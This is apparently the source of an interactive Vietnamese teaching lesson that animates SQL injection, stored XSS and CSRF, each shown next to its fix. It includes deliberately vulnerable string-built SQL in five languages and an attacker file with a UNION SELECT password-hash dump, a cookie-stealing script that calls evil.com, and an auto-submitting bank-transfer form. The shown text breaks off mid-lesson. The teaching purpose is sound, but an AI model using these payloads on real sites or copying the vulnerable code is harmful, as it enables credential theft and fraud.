import type { CSSProperties, ReactNode } from 'react';
import type { CodeFile, Lesson, Tone, ViewProps } from '../engine/types';
import { recorder, log } from '../engine/recorder';
import { Box, Html, Label, Packet, Pill, Stage, Wire, type PacketLayer } from '../viz/primitives';

/* ---------------- Mô hình ---------------- */

type Attack = 'sqli' | 'xss' | 'csrf';
type LayerSt = 'off' | 'on' | 'hit' | 'miss';

/** Một đoạn chữ trong bảng: có màu riêng, có thể tô nền. */
interface Seg {
  t: string;
  tone?: Tone;
  hl?: boolean;
}
interface Panel {
  title: string;
  tone: Tone;
  rows: Seg[][];
}
interface S {
  active: string[];
  st: Record<string, { text: string; tone: Tone }>;
  pkt: { key: string; at: number; layers: PacketLayer[]; caption: string } | null;
  left: Panel | null;
  right: Panel | null;
  layers: { name: string; st: LayerSt }[];
  verdict: { text: string; tone: Tone };
}

interface Actor {
  id: string;
  title: string;
  sub: string;
  tone: Tone;
}
const ACTORS: Record<Attack, Actor[]> = {
  sqli: [
    { id: 'hacker', title: 'Kẻ tấn công', sub: 'trình duyệt / curl', tone: 'danger' },
    { id: 'server', title: 'API Express', sub: 'shop.vn', tone: 'app' },
    { id: 'db', title: 'Postgres', sub: 'orders, users', tone: 'kernel' },
  ],
  xss: [
    { id: 'hacker', title: 'Kẻ tấn công', sub: 'gửi bình luận', tone: 'danger' },
    { id: 'server', title: 'Server blog.vn', sub: 'Express + DB', tone: 'app' },
    { id: 'victim', title: 'Nạn nhân', sub: 'trình duyệt, đã login', tone: 'net' },
    { id: 'evil', title: 'evil.com', sub: 'máy thu cookie', tone: 'danger' },
  ],
  csrf: [
    { id: 'evil', title: 'evil.com', sub: 'trang "nhận quà"', tone: 'danger' },
    { id: 'victim', title: 'Nạn nhân', sub: 'trình duyệt, đã login', tone: 'net' },
    { id: 'bank', title: 'Server bank.vn', sub: 'POST /transfer', tone: 'app' },
  ],
};
const LAYERS: Record<Attack, string[]> = {
  sqli: ['Parameterized query', 'DB role ít quyền'],
  xss: ['Escape output', 'CSP', 'HttpOnly cookie'],
  csrf: ['SameSite=Lax', 'CSRF token'],
};

/* ---------------- Code ---------------- */

const ROUTES: CodeFile['variants'] = {
  go: {
    file: 'routes.go',
    source: `// routes.go: net/http + pgx.  ❌ = bản lỗi, ✅ = bản an toàn

// ---- Cookie phiên đăng nhập ----
func setSession(w http.ResponseWriter, sid string) {
	http.SetCookie(w, &http.Cookie{Name: "sid", Value: sid}) // ❌ «cookieBad»
	http.SetCookie(w, &http.Cookie{Name: "sid", Value: sid, HttpOnly: true, Secure: true, // ✅ «cookieGood»
		SameSite: http.SameSiteLaxMode}) «cookieGood»
}

// ---- 1. SQL injection: tìm đơn theo mã ----
func findOrdersBad(userID int64, q string) (pgx.Rows, error) { // ❌ «badFn»
	sql := "SELECT code, total FROM orders WHERE user_id = " + «concat»
		strconv.FormatInt(userID, 10) + " AND code = '" + q + "'" «concat»
	return db.Query(ctx, sql) // MỘT chuỗi: SQL lẫn dữ liệu «badQuery»
}
func findOrders(userID int64, q string) (pgx.Rows, error) { // ✅ «goodFn»
	return db.Query(ctx, «goodFn»
		"SELECT code, total FROM orders WHERE user_id = $1 AND code = $2", «goodFn,param»
		userID, q) // SQL và dữ liệu đi riêng «goodFn,param»
}
mux.HandleFunc("GET /orders", func(w http.ResponseWriter, r *http.Request) {
	q := r.URL.Query().Get("q") // người dùng gõ gì cũng được
	rows, _ := findOrders(userID(r), q) «callFind»
	orders, _ := pgx.CollectRows(rows, pgx.RowToStructByName[Order])
	json.NewEncoder(w).Encode(orders) «json»
})

// ---- 2. Stored XSS: bình luận ----
mux.HandleFunc("POST /comments", func(w http.ResponseWriter, r *http.Request) { «commentPost»
	db.Exec(ctx, "INSERT INTO comments(body) VALUES ($1)", r.FormValue("body")) «commentPost»
	http.Redirect(w, r, "/post/1", http.StatusSeeOther) // lưu nguyên văn: không sao cả «commentPost»
})
mux.HandleFunc("GET /post/1", func(w http.ResponseWriter, r *http.Request) {
	var bad, good strings.Builder
	for _, c := range queryStrings("SELECT body FROM comments") {
		bad.WriteString("<p>" + c + "</p>")                     // ❌ «renderBad»
		good.WriteString("<p>" + html.EscapeString(c) + "</p>") // ✅ (html/template tự làm) «renderGood»
	}
	w.Header().Set("Content-Security-Policy", // ✅ «csp»
		"script-src 'self'; connect-src 'self'") «csp»
	io.WriteString(w, layout(good.String())) «send»
})

// ---- 3. CSRF: chuyển tiền ----
mux.HandleFunc("GET /transfer", func(w http.ResponseWriter, r *http.Request) {
	s := session(r)
	if s.CSRF == "" { s.CSRF = rand.Text() } // ✅ token ngẫu nhiên «csrfIssue»
	transferForm.Execute(w, s.CSRF)          // input hidden _csrf
})
mux.HandleFunc("POST /transfer", func(w http.ResponseWriter, r *http.Request) {
	s := session(r)
	if s.UserID == 0 { w.WriteHeader(401); return } // nhờ cookie sid «auth»
	if r.FormValue("_csrf") != s.CSRF { // ✅ «csrfCheck»
		http.Error(w, "CSRF token sai", 403); return «csrfCheck»
	}
	transfer(s.UserID, r.FormValue("to"), r.FormValue("amount")) «transfer»
	io.WriteString(w, "Đã chuyển") «done»
})
`,
  },
  node: {
    file: 'routes.ts',
    source: `// routes.ts: Express + pg.  ❌ = bản lỗi, ✅ = bản an toàn
import express, { type Response } from "express";
import crypto from "node:crypto";
import escapeHtml from "escape-html";
const app = express();
app.use(express.urlencoded({ extended: false }));

// ---- Cookie phiên đăng nhập ----
function setSession(res: Response, sid: string) {
  res.cookie("sid", sid);                                    // ❌ «cookieBad»
  res.cookie("sid", sid, { httpOnly: true, secure: true,     // ✅ «cookieGood»
                           sameSite: "lax" }); «cookieGood»
}

// ---- 1. SQL injection: tìm đơn theo mã ----
function findOrdersBad(userId: number, q: string) {          // ❌ «badFn»
  const sql = "SELECT code, total FROM orders WHERE user_id = " «concat»
            + userId + " AND code = '" + q + "'"; «concat»
  return db.query(sql);           // MỘT chuỗi: SQL lẫn dữ liệu «badQuery»
}
function findOrders(userId: number, q: string) {             // ✅ «goodFn»
  return db.query( «goodFn»
    "SELECT code, total FROM orders WHERE user_id = $1 AND code = $2", «goodFn,param»
    [userId, q]);                 // SQL và dữ liệu đi riêng «goodFn,param»
}
app.get("/orders", async (req, res) => {
  const q = String(req.query.q);  // người dùng gõ gì cũng được
  const { rows } = await findOrders(req.user.id, q); «callFind»
  res.json(rows); «json»
});

// ---- 2. Stored XSS: bình luận ----
app.post("/comments", async (req, res) => { «commentPost»
  await db.query("INSERT INTO comments(body) VALUES ($1)", [req.body.body]); «commentPost»
  res.redirect("/post/1");        // lưu nguyên văn: không sao cả «commentPost»
});
app.get("/post/1", async (req, res) => {
  const { rows } = await db.query("SELECT body FROM comments");
  const bad  = rows.map((c) => "<p>" + c.body + "</p>");             // ❌ «renderBad»
  const good = rows.map((c) => "<p>" + escapeHtml(c.body) + "</p>"); // ✅ «renderGood»
  res.set("Content-Security-Policy",                                 // ✅ «csp»
          "script-src 'self'; connect-src 'self'"); «csp»
  res.send(layout(good.join(""))); «send»
});

// ---- 3. CSRF: chuyển tiền ----
app.get("/transfer", (req, res) => {
  req.session.csrf ??= crypto.randomBytes(32).toString("hex");      // ✅ «csrfIssue»
  res.send(transferForm({ csrf: req.session.csrf })); // input hidden _csrf
});
app.post("/transfer", async (req, res) => {
  if (!req.session.userId) return res.status(401).end(); // nhờ cookie sid «auth»
  if (req.body._csrf !== req.session.csrf)                           // ✅ «csrfCheck»
    return res.status(403).send("CSRF token sai"); «csrfCheck»
  await transfer(req.session.userId, req.body.to, req.body.amount); «transfer»
  res.send("Đã chuyển"); «done»
});
`,
  },
  java: {
    file: 'ShopController.java',
    source: `// ShopController.java: Spring Boot + JdbcTemplate.  ❌ = bản lỗi, ✅ = bản an toàn
@RestController
class ShopController {
  // ---- Cookie phiên đăng nhập ----
  void setSession(HttpServletResponse res, String sid) {
    res.addHeader("Set-Cookie", "sid=" + sid);                               // ❌ «cookieBad»
    res.addHeader("Set-Cookie", ResponseCookie.from("sid", sid).httpOnly(true).secure(true) // ✅ «cookieGood»
        .sameSite("Lax").build().toString()); «cookieGood»
  }

  // ---- 1. SQL injection: tìm đơn theo mã ----
  List<Order> findOrdersBad(long userId, String q) {                         // ❌ «badFn»
    String sql = "SELECT code, total FROM orders WHERE user_id = " «concat»
        + userId + " AND code = '" + q + "'"; «concat»
    return jdbc.query(sql, ORDER_ROW);  // MỘT chuỗi: SQL lẫn dữ liệu «badQuery»
  }
  List<Order> findOrders(long userId, String q) {                            // ✅ «goodFn»
    return jdbc.query( «goodFn»
        "SELECT code, total FROM orders WHERE user_id = ? AND code = ?", «goodFn,param»
        ORDER_ROW, userId, q);          // SQL và dữ liệu đi riêng «goodFn,param»
  }
  @GetMapping("/orders")  // q: người dùng gõ gì cũng được
  List<Order> orders(@RequestParam String q, @AuthenticationPrincipal User u) {
    List<Order> rows = findOrders(u.id(), q); «callFind»
    return rows;                        // Jackson → JSON «json»
  }

  // ---- 2. Stored XSS: bình luận ----
  @PostMapping("/comments")
  ResponseEntity<Void> comment(@RequestParam String body) { «commentPost»
    jdbc.update("INSERT INTO comments(body) VALUES (?)", body); «commentPost»
    return ResponseEntity.status(303).location(URI.create("/post/1")).build(); // lưu nguyên văn «commentPost»
  }
  @GetMapping(value = "/post/1", produces = "text/html")
  ResponseEntity<String> post() {
    List<String> rows = jdbc.queryForList("SELECT body FROM comments", String.class);
    String bad  = rows.stream().map(c -> "<p>" + c + "</p>").collect(joining());                      // ❌ «renderBad»
    String good = rows.stream().map(c -> "<p>" + HtmlUtils.htmlEscape(c) + "</p>").collect(joining()); // ✅ «renderGood»
    return ResponseEntity.ok() «send»
        .header("Content-Security-Policy", «csp»
                "script-src 'self'; connect-src 'self'")                       // ✅ «csp»
        .body(layout(good)); «send»
  }

  // ---- 3. CSRF: chuyển tiền (Spring Security có sẵn; viết tay để thấy cơ chế) ----
  @GetMapping(value = "/transfer", produces = "text/html")
  String form(HttpSession s) {
    if (s.getAttribute("csrf") == null) s.setAttribute("csrf", HexFormat.of().formatHex(randomBytes(32))); // ✅ «csrfIssue»
    return transferForm((String) s.getAttribute("csrf"));                   // input hidden _csrf
  }
  @PostMapping("/transfer")
  ResponseEntity<String> transfer(@RequestParam Map<String, String> f, HttpSession s) {
    if (s.getAttribute("userId") == null) return ResponseEntity.status(401).build(); // nhờ cookie sid «auth»
    if (!Objects.equals(f.get("_csrf"), s.getAttribute("csrf")))             // ✅ «csrfCheck»
      return ResponseEntity.status(403).body("CSRF token sai"); «csrfCheck»
    transfers.run((Long) s.getAttribute("userId"), f.get("to"), f.get("amount")); «transfer»
    return ResponseEntity.ok("Đã chuyển"); «done»
  }
}
`,
  },
  csharp: {
    file: 'Program.cs',
    source: `// Program.cs: ASP.NET Core minimal API + Npgsql/Dapper.  ❌ = bản lỗi, ✅ = bản an toàn

// ---- Cookie phiên đăng nhập ----
void SetSession(HttpResponse res, string sid) {
    res.Cookies.Append("sid", sid);                                          // ❌ «cookieBad»
    res.Cookies.Append("sid", sid, new CookieOptions { HttpOnly = true, Secure = true, // ✅ «cookieGood»
                                                       SameSite = SameSiteMode.Lax }); «cookieGood»
}

// ---- 1. SQL injection: tìm đơn theo mã ----
Task<IEnumerable<Order>> FindOrdersBad(long userId, string q) {             // ❌ «badFn»
    var sql = "SELECT code, total FROM orders WHERE user_id = " «concat»
            + userId + " AND code = '" + q + "'"; «concat»
    return db.QueryAsync<Order>(sql);   // MỘT chuỗi: SQL lẫn dữ liệu «badQuery»
}
Task<IEnumerable<Order>> FindOrders(long userId, string q) =>               // ✅ «goodFn»
    db.QueryAsync<Order>( «goodFn»
        "SELECT code, total FROM orders WHERE user_id = @userId AND code = @q", «goodFn,param»
        new { userId, q });             // SQL và dữ liệu đi riêng «goodFn,param»
app.MapGet("/orders", async (string q, ClaimsPrincipal user) => {           // q: người dùng gõ gì cũng được
    var rows = await FindOrders(user.Id(), q); «callFind»
    return Results.Json(rows); «json»
});

// ---- 2. Stored XSS: bình luận ----
app.MapPost("/comments", async ([FromForm] string body) => { «commentPost»
    await db.ExecuteAsync("INSERT INTO comments(body) VALUES (@body)", new { body }); «commentPost»
    return Results.Redirect("/post/1"); // lưu nguyên văn: không sao cả «commentPost»
});
app.MapGet("/post/1", async (HttpResponse res) => {
    var rows = await db.QueryAsync<string>("SELECT body FROM comments");
    var bad  = string.Concat(rows.Select(c => "<p>" + c + "</p>"));                         // ❌ «renderBad»
    var good = string.Concat(rows.Select(c => "<p>" + WebUtility.HtmlEncode(c) + "</p>")); // ✅ «renderGood»
    res.Headers.ContentSecurityPolicy =                                      // ✅ «csp»
        "script-src 'self'; connect-src 'self'"; «csp»
    return Results.Content(Layout(good), "text/html"); «send»
});

// ---- 3. CSRF: chuyển tiền (thực tế: AddAntiforgery; viết tay để thấy cơ chế) ----
app.MapGet("/transfer", (HttpContext ctx) => {
    if (ctx.Session.GetString("csrf") is null)
        ctx.Session.SetString("csrf", Convert.ToHexString(RandomNumberGenerator.GetBytes(32))); // ✅ «csrfIssue»
    return Results.Content(TransferForm(ctx.Session.GetString("csrf")!), "text/html"); // input hidden _csrf
});
app.MapPost("/transfer", async (HttpContext ctx) => {
    if (ctx.Session.GetInt32("userId") is not int uid) return Results.StatusCode(401); // nhờ cookie sid «auth»
    var form = await ctx.Request.ReadFormAsync();
    if (form["_csrf"] != ctx.Session.GetString("csrf"))                     // ✅ «csrfCheck»
        return Results.Text("CSRF token sai", statusCode: 403); «csrfCheck»
    await Transfer(uid, form["to"]!, form["amount"]!); «transfer»
    return Results.Text("Đã chuyển"); «done»
});
`,
  },
  rust: {
    file: 'routes.rs',
    source: `// routes.rs: axum + sqlx + tower-sessions.  ❌ = bản lỗi, ✅ = bản an toàn

// ---- Cookie phiên đăng nhập ----
fn set_session(jar: CookieJar, sid: String) -> CookieJar {
    let jar = jar.add(Cookie::new("sid", sid.clone()));                    // ❌ «cookieBad»
    jar.add(Cookie::build(("sid", sid)).http_only(true).secure(true)       // ✅ «cookieGood»
        .same_site(SameSite::Lax)) «cookieGood»
}

// ---- 1. SQL injection: tìm đơn theo mã ----
async fn find_orders_bad(db: &PgPool, user_id: i64, q: &str) -> sqlx::Result<Vec<Order>> { // ❌ «badFn»
    let sql = format!("SELECT code, total FROM orders WHERE user_id = {} AND code = '{}'", «concat»
                      user_id, q); «concat»
    sqlx::query_as(&sql).fetch_all(db).await // MỘT chuỗi: SQL lẫn dữ liệu «badQuery»
}
async fn find_orders(db: &PgPool, user_id: i64, q: &str) -> sqlx::Result<Vec<Order>> { // ✅ «goodFn»
    sqlx::query_as("SELECT code, total FROM orders WHERE user_id = $1 AND code = $2") «goodFn,param»
        .bind(user_id).bind(q).fetch_all(db).await // SQL và dữ liệu đi riêng «goodFn,param»
}
async fn orders(State(db): State<PgPool>, user: User, Query(p): Query<Search>) -> Json<Vec<Order>> {
    let rows = find_orders(&db, user.id, &p.q).await.unwrap(); // p.q: người dùng gõ gì cũng được «callFind»
    Json(rows) «json»
}

// ---- 2. Stored XSS: bình luận ----
async fn comment(State(db): State<PgPool>, Form(c): Form<NewComment>) -> Redirect { «commentPost»
    sqlx::query("INSERT INTO comments(body) VALUES ($1)").bind(&c.body).execute(&db).await.unwrap(); «commentPost»
    Redirect::to("/post/1") // lưu nguyên văn: không sao cả «commentPost»
}
async fn post(State(db): State<PgPool>) -> impl IntoResponse {
    let rows: Vec<String> = sqlx::query_scalar("SELECT body FROM comments").fetch_all(&db).await.unwrap();
    let bad: String = rows.iter().map(|c| format!("<p>{c}</p>")).collect();                              // ❌ «renderBad»
    let good: String = rows.iter().map(|c| format!("<p>{}</p>", html_escape::encode_text(c))).collect(); // ✅ «renderGood»
    ([("Content-Security-Policy",                                          // ✅ «csp»
       "script-src 'self'; connect-src 'self'")], «csp»
     Html(layout(&good))) «send»
}

// ---- 3. CSRF: chuyển tiền ----
async fn transfer_form(session: Session) -> Html<String> {
    let csrf = match session.get::<String>("csrf").await.unwrap() {
        Some(t) => t,
        None => { let t = hex::encode(rand::random::<[u8; 32]>()); session.insert("csrf", &t).await.unwrap(); t } // ✅ «csrfIssue»
    };
    Html(transfer_html(&csrf)) // input hidden _csrf
}
async fn transfer(session: Session, Form(f): Form<TransferReq>) -> (StatusCode, &'static str) {
    let Some(uid) = session.get::<i64>("user_id").await.unwrap() else { return (StatusCode::UNAUTHORIZED, "") }; // nhờ cookie sid «auth»
    if Some(f.csrf) != session.get::<String>("csrf").await.unwrap() { // f.csrf ← field _csrf ✅ «csrfCheck»
        return (StatusCode::FORBIDDEN, "CSRF token sai"); «csrfCheck»
    }
    do_transfer(uid, &f.to, f.amount).await; «transfer»
    (StatusCode::OK, "Đã chuyển") «done»
}
`,
  },
};

const ATTACKER_TXT = `== Payload của kẻ tấn công ==

-- 1. SQL injection: gõ vào ô "mã đơn"
' UNION SELECT email, pw_hash FROM users--

<!-- 2. Stored XSS: nội dung bình luận gửi lên blog.vn -->
<img src=x onerror="fetch('https://evil.com/c?'+document.cookie)">

<!-- 3. CSRF: evil.com/gift.html, dụ nạn nhân mở -->
<h1>Chúc mừng! Bạn trúng iPhone 17</h1>
<form id="f" method="POST" action="https://bank.vn/transfer">
  <input type="hidden" name="to" value="hacker-acc">
  <input type="hidden" name="amount" value="50000000">
</form>
<script>document.getElementById("f").submit();</script>
`;

const WIRE_TXT = `# Những gì Postgres thật sự nhận (giao thức wire, rút gọn)
# bật log: ALTER SYSTEM SET log_statement = 'all';

# ❌ Nối chuỗi → một message Query ('Q'): SQL + dữ liệu chung 1 chuỗi
Q  SELECT code, total FROM orders WHERE user_id = 42
     AND code = '' UNION SELECT email, pw_hash FROM users--'

# ✅ Parameterized → Parse / Bind / Execute
P  SELECT code, total FROM orders WHERE user_id = $1 AND code = $2
B  $1 = '42'
   $2 = ''' UNION SELECT email, pw_hash FROM users--'
E  (chạy kế hoạch đã có, so sánh code với đúng chuỗi đó)

# Lớp 2: role của service tìm kiếm chỉ đọc được orders
CREATE ROLE orders_reader LOGIN;
GRANT SELECT ON orders TO orders_reader;  -- không có quyền trên users
`;

const SRC: Record<string, string> = { 'attacker.txt': ATTACKER_TXT, 'postgres-wire.txt': WIRE_TXT };
/** Tìm số dòng theo nội dung (tránh đếm tay). */
function at(file: string, ...needles: string[]): string {
  const lines = SRC[file].split('\n');
  const nums = needles.map((n) => {
    const i = lines.findIndex((l) => l.includes(n));
    if (i < 0) throw new Error(`không thấy "${n}" trong ${file}`);
    return i + 1;
  });
  return `${file}:${nums.join(',')}`;
}
function range(file: string, a: string, b: string): string {
  const lines = SRC[file].split('\n');
  const i = lines.findIndex((l) => l.includes(a));
  const j = lines.findIndex((l, k) => k >= i && l.includes(b));
  if (i < 0 || j < 0) throw new Error(`không thấy "${a}".."${b}" trong ${file}`);
  return `${file}:${i + 1}-${j + 1}`;
}

/* ---------------- Tiện ích dựng bảng ---------------- */

const g = (t: string, tone?: Tone, hl?: boolean): Seg => ({ t, tone, hl });
const row = (...segs: (Seg | string)[]): Seg[] => segs.map((x) => (typeof x === 'string' ? { t: x } : x));
const panel = (title: string, tone: Tone, rows: (Seg[] | string)[]): Panel => ({
  title,
  tone,
  rows: rows.map((r) => (typeof r === 'string' ? [{ t: r }] : r)),
});

const PAYLOAD = "' UNION SELECT email, pw_hash FROM users--";
const XSS = `<img src=x onerror="fetch('https://evil.com/c?'+document.cookie)">`;
const XSS_ESC = '&lt;img src=x onerror=&quot;fetch(&#39;https://evil.com/c?&#39;+document.cookie)&quot;&gt;';

const DB_PANEL = panel('Dữ liệu trong Postgres', 'kernel', [
  row(g('orders', 'kernel'), g('  (user_id, code, total)', 'muted')),
  '  42  A100      350.000',
  '  42  A101      120.000',
  '   7  B200    9.900.000',
  row(g('users', 'kernel'), g('  (email, pw_hash)', 'muted')),
  '  an@shop.vn     $2b$10$Xk3fQ…',
  '  binh@shop.vn   $2b$10$9QaLp…',
  '  admin@shop.vn  $2b$10$Lm7Rc…',
]);

/* ---------------- Kịch bản ---------------- */

function build(inputs: Record<string, unknown>) {
  const attack = (['sqli', 'xss', 'csrf'].includes(String(inputs.attack)) ? String(inputs.attack) : 'sqli') as Attack;
  const def = inputs.defense === true;
  const r = recorder<S>({
    active: [],
    st: {},
    pkt: null,
    left: null,
    right: null,
    layers: LAYERS[attack].map((name) => ({ name, st: def ? 'on' : 'off' })),
    verdict: { text: def ? 'phòng thủ: BẬT' : 'phòng thủ: TẮT', tone: def ? 'ok' : 'muted' },
  });
  if (attack === 'sqli') buildSqli(r, def);
  else if (attack === 'xss') buildXss(r, def);
  else buildCsrf(r, def);
  return r.frames;
}

type R = ReturnType<typeof recorder<S>>;

/* ---------- 1. SQL injection ---------- */

function buildSqli(r: R, def: boolean) {
  r.step(
    {
      title: 'Ô tìm đơn hàng theo mã',
      note: (
        <>
          <p>
            API <code>GET /orders?q=...</code> trả các đơn của người đang đăng nhập (user 42) có mã bằng <code>q</code>. Trong DB có cả
            bảng <code>users</code> chứa email và hash mật khẩu của mọi người: thứ kẻ tấn công thèm nhất.
          </p>
          <p>
            Bài này đang chạy bản <b>{def ? 'an toàn: parameterized query' : 'lỗi: nối chuỗi SQL'}</b>. Hãy để ý cột bên phải: đó là
            đúng chuỗi byte Postgres nhận được.
          </p>
        </>
      ),
      code: def ? 'routes:@goodFn' : 'routes:@badFn,@concat,@badQuery',
      log: log.app(`GET /orders → ${def ? 'findOrders (parameterized)' : 'findOrdersBad (nối chuỗi)'}`),
    },
    (s) => {
      s.st = { hacker: { text: 'user 42 (tài khoản thường)', tone: 'muted' }, server: { text: 'chờ request', tone: 'muted' }, db: { text: '3 orders, 3 users', tone: 'muted' } };
      s.left = DB_PANEL;
      s.right = panel('SQL mà Postgres nhận', 'muted', [row(g('(chưa có truy vấn)', 'muted'))]);
    },
  );

  r.step(
    {
      title: 'Dùng bình thường: q = A100',
      note: (
        <p>
          Người dùng gõ <code>A100</code>. {def ? 'Câu SQL có sẵn hai chỗ trống $1, $2; giá trị đi kèm như một mảng riêng.' : 'Code dán chuỗi đó vào giữa hai dấu nháy đơn.'} Kết
          quả: đúng một đơn. Mọi thứ trông ổn, test đều xanh. Lỗ hổng SQL injection không bao giờ lộ ra khi dữ liệu "ngoan".
        </p>
      ),
      code: def ? 'routes:@callFind' : 'routes:@concat',
      log: [log.net('GET /orders?q=A100'), log.ok('200 → [{code:"A100", total:350000}]')],
    },
    (s) => {
      s.active = ['hacker', 'server'];
      s.pkt = { key: 'req1', at: 0.5, layers: ['HTTP GET /orders', { text: '?q=A100', tone: 'app' }], caption: 'dữ liệu bình thường' };
      s.right = def
        ? panel('SQL mà Postgres nhận (Parse + Bind)', 'kernel', [
            row(g('P ', 'muted'), 'SELECT code, total FROM orders WHERE user_id = ', g('$1', 'dns', true), ' AND code = ', g('$2', 'dns', true)),
            row(g('B ', 'muted'), g('$1', 'dns'), ' = ', g("'42'", 'app', true), '   ', g('$2', 'dns'), ' = ', g("'A100'", 'app', true)),
            '',
            row(g('→ 1 dòng: A100  350.000', 'ok')),
          ])
        : panel('SQL mà Postgres nhận (Query)', 'kernel', [
            row(g('Q ', 'muted'), 'SELECT code, total FROM orders WHERE user_id = 42 AND code = ', "'", g('A100', 'app', true), "'"),
            '',
            row(g('→ 1 dòng: A100  350.000', 'ok')),
          ]);
    },
  );

  r.step(
    {
      title: 'Kẻ tấn công gõ một dấu nháy',
      note: (
        <>
          <p>
            Kẻ tấn công (cũng là một user bình thường) gõ vào ô tìm kiếm: <code>{PAYLOAD}</code>. Dấu <code>'</code> đầu tiên nhằm{' '}
            <b>đóng</b> chuỗi literal mà code mở sẵn; phần sau là SQL của hắn; <code>--</code> biến dấu nháy thừa ở cuối thành comment.
          </p>
          <p className="muted">Thường hắn thử trước bằng một dấu nháy đơn: nếu API trả lỗi 500 "syntax error", hắn biết có cửa.</p>
        </>
      ),
      code: at('attacker.txt', "' UNION SELECT"),
      log: log.net(`GET /orders?q=${encodeURIComponent(PAYLOAD).slice(0, 32)}…`),
    },
    (s) => {
      s.active = ['hacker', 'server'];
      s.st.hacker = { text: 'gửi payload', tone: 'danger' };
      s.st.server = { text: 'nhận q từ query string', tone: 'app' };
      s.pkt = { key: 'req2', at: 0.5, layers: ['HTTP GET /orders', { text: "?q=' UNION SELECT…", tone: 'danger' }], caption: 'chỉ là một chuỗi ký tự' };
    },
  );

  if (!def) {
    r.step(
      {
        title: 'Code nối chuỗi: dữ liệu dán vào giữa SQL',
        note: (
          <>
            <p>
              <code>findOrdersBad</code> ghép <code>"... code = '" + q + "'"</code>. JavaScript không biết đây là SQL; nó chỉ nối các
              chuỗi. Kết quả là một câu SQL mới mà <b>tác giả thật sự</b> của nó một nửa là bạn, một nửa là kẻ tấn công.
            </p>
            <p>Nhìn cột phải: phần tô đỏ đến từ người dùng, nhưng giờ nó nằm ở vị trí của CODE, không phải của dữ liệu.</p>
          </>
        ),
        code: 'routes:@concat',
        log: log.app('sql = "...code = \'" + q + "\'"'),
      },
      (s) => {
        s.active = ['server'];
        s.st.server = { text: 'ghép chuỗi SQL', tone: 'danger' };
        s.pkt = null;
        s.right = panel('Chuỗi sql sau khi nối', 'danger', [
          row('SELECT code, total FROM orders WHERE user_id = 42 AND code = ', "'", g("' UNION SELECT email, pw_hash FROM users--", 'danger', true), "'"),
          '',
          row(g('đỏ = do người dùng gõ, nhưng nằm ở chỗ của code', 'muted')),
        ]);
      },
    );

    r.step(
      {
        title: 'Postgres nhận một message Query duy nhất',
        note: (
          <>
            <p>
              Câu SQL đã ghép sẵn được gửi đi không kèm tham số, nên driver (pg, pgx, JDBC, Npgsql, sqlx…) gửi một message <b>Query ('Q')</b>: toàn bộ
              câu SQL dạng text. Postgres không thể biết đoạn nào do lập trình viên viết, đoạn nào do người dùng gõ. Nó chỉ thấy chữ.
            </p>
          </>
        ),
        code: range('postgres-wire.txt', '# ❌ Nối chuỗi', "AND code = '' UNION"),
        log: log.net("→ Postgres: Q \"SELECT ... code = '' UNION SELECT ...\""),
      },
      (s) => {
        s.active = ['server', 'db'];
        s.st.db = { text: 'parse câu SQL', tone: 'kernel' };
        s.pkt = { key: 'q', at: 1.5, layers: [{ text: 'PG Query', tone: 'kernel' }, { text: "…code = '' UNION…", tone: 'danger' }], caption: 'SQL + dữ liệu chung 1 chuỗi' };
      },
    );

    r.step(
      {
        title: 'Parser đọc ra một câu SQL hoàn toàn khác',
        note: (
          <>
            <p>Parser tách token và thấy ba mảnh:</p>
            <ul>
              <li>
                <code>code = ''</code>: so sánh với chuỗi rỗng (không đơn nào khớp, kẻ tấn công không cần).
              </li>
              <li>
                <code>UNION SELECT email, pw_hash FROM users</code>: một truy vấn thứ hai, cùng số cột, ghép kết quả vào.
              </li>
              <li>
                <code>--'</code>: comment, nuốt mất dấu nháy cuối mà code thêm vào. Câu SQL hợp lệ, không lỗi cú pháp.
              </li>
            </ul>
          </>
        ),
        code: at('postgres-wire.txt', "AND code = '' UNION"),
        log: log.warn('parser: 2 SELECT + UNION, comment ở cuối'),
      },
      (s) => {
        s.active = ['db'];
        s.pkt = null;
        s.right = panel('Postgres hiểu câu SQL thành', 'danger', [
          row(g('SELECT ', 'kernel'), 'code, total ', g('FROM ', 'kernel'), 'orders'),
          row(g('  WHERE ', 'kernel'), 'user_id = 42 ', g('AND ', 'kernel'), "code = ''"),
          row(g('UNION SELECT ', 'danger', true), g('email, pw_hash ', 'danger', true), g('FROM users', 'danger', true)),
          row(g("--'", 'muted'), g('   ← comment, bị bỏ qua', 'muted')),
          '',
          row(g('Dữ liệu đã biến thành code.', 'danger')),
        ]);
      },
    );

    r.step(
      {
        title: 'Kết quả: email và hash mật khẩu của mọi người',
        note: (
          <p>
            Vế đầu trả 0 dòng, vế UNION trả toàn bộ bảng users. Postgres làm đúng những gì nó được bảo: lỗi không nằm ở DB. Cột "code"
            giờ chứa email, cột "total" chứa hash mật khẩu.
          </p>
        ),
        code: 'routes:@badQuery',
        log: log.warn('3 rows from users'),
      },
      (s) => {
        s.active = ['db', 'server'];
        s.st.db = { text: 'trả 3 dòng từ users', tone: 'danger' };
        s.pkt = { key: 'rows', at: 1.5, layers: [{ text: 'PG 3 rows', tone: 'kernel' }, { text: 'email, pw_hash', tone: 'danger' }], caption: 'rò rỉ bảng users' };
        s.left = panel('Kết quả truy vấn', 'danger', [
          row(g('code', 'muted'), g('             total', 'muted')),
          'an@shop.vn       $2b$10$Xk3fQ…',
          'binh@shop.vn     $2b$10$9QaLp…',
          'admin@shop.vn    $2b$10$Lm7Rc…',
        ]);
      },
    );

    r.step(
      {
        title: 'API trả nguyên JSON cho kẻ tấn công',
        note: (
          <>
            <p>
              Handler trả <code>rows</code> dạng JSON về. Kẻ tấn công có email admin và hash bcrypt, đem đi bẻ offline. Với payload khác hắn có
              thể đọc bảng bất kỳ, sửa dữ liệu (<code>; UPDATE ...</code> khi driver cho chạy nhiều câu), hoặc dò từng bit bằng
              time-based injection (<code>pg_sleep</code>) ngay cả khi API không trả dữ liệu.
            </p>
          </>
        ),
        code: 'routes:@json',
        log: log.warn('200 → [{code:"admin@shop.vn", total:"$2b$10$..."}]'),
      },
      (s) => {
        s.active = ['server', 'hacker'];
        s.st.hacker = { text: 'có hash của admin!', tone: 'danger' };
        s.st.server = { text: '200 OK', tone: 'danger' };
        s.pkt = { key: 'resp', at: 0.5, layers: ['HTTP 200', { text: 'admin@shop.vn …', tone: 'danger' }], caption: 'dữ liệu người khác' };
        s.layers = s.layers.map((l) => ({ ...l, st: 'miss' }));
        s.verdict = { text: 'tấn công THÀNH CÔNG', tone: 'danger' };
      },
    );

    r.step(
      {
        title: 'Vì sao "escape dấu nháy" không phải lời giải',
        note: (
          <>
            <p>
